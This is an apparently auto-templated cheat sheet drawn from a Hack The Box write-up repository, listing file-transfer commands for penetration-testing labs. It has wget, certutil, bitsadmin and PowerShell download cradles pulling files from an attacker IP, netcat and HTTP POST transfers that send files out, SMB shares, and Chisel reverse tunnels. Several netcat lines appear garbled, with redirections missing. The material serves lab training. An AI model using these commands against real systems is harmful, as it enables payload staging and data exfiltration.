# File Transfer Cheatsheet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DE781307996034C3`
> Repository: momenbasel/htb-writeups
> Original path: resources/cheatsheets/file-transfers.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/file-transfers.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Hack The Box
**Difficulty:** 

## Description

Public hack the box write-up for File Transfer Cheatsheet.

## Concept

Public hack the box write-up for File Transfer Cheatsheet.

## Objective

Reproduce the documented solution for File Transfer Cheatsheet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, wget, netcat, python, file, impacket

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Python HTTP server
python3 -m http.server 80

# On target - wget
wget http://10.10.14.X/file -O /tmp/file

# On target - curl
curl http://10.10.14.X/file -o /tmp/file

# On target - bash (no wget/curl)
cat  /tmp/file

# Netcat
# Attacker:
nc -lvnp 4444  file

# SCP
scp file user@10.10.10.X:/tmp/file

# Base64
# Attacker:
base64 -w0 file; echo
# Target:
echo "base64string" | base64 -d > file
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
# PowerShell download
Invoke-WebRequest -Uri http://10.10.14.X/file -OutFile C:\temp\file
(New-Object Net.WebClient).DownloadFile('http://10.10.14.X/file','C:\temp\file')
iwr http://10.10.14.X/file -o C:\temp\file

# Certutil
certutil -urlcache -split -f http://10.10.14.X/file C:\temp\file

# Bitsadmin
bitsadmin /transfer job http://10.10.14.X/file C:\temp\file

# curl (Windows 10+)
curl http://10.10.14.X/file -o C:\temp\file

# SMB share
# Attacker:
impacket-smbserver share . -smb2support
# Target:
copy \\10.10.14.X\share\file C:\temp\file

# SMB with auth (for newer Windows)
# Attacker:
impacket-smbserver share . -smb2support -user test -password test
# Target:
net use \\10.10.14.X\share /user:test test
copy \\10.10.14.X\share\file C:\temp\file
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
# Netcat
# Attacker:
nc -lvnp 4444 > file
# Target:
nc 10.10.14.X 4444  file

# HTTP POST
# Attacker:
python3 -c "
from http.server import HTTPServer, BaseHTTPRequestHandler
class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers['Content-Length'])
        data = self.rfile.read(length)
        with open('received_file', 'wb') as f:
            f.write(data)
        self.send_response(200)
        self.end_headers()
HTTPServer(('0.0.0.0', 80), Handler).serve_forever()
"
# Target:
curl -X POST http://10.10.14.X -d @/path/to/file

# SCP (if you have SSH access)
scp user@10.10.10.X:/path/to/file ./file
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
# Through SSH tunnel
ssh -L 8888:internal_host:80 user@10.10.10.X
wget http://127.0.0.1:8888/file

# Through Chisel
# Attacker: chisel server -p 8080 --reverse
# Target: ./chisel client 10.10.14.X:8080 R:socks
# Then use proxychains

# Through Ligolo-ng
# Setup tunnel, then transfer directly to internal hosts
```

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `resources/cheatsheets/file-transfers.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/file-transfers.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
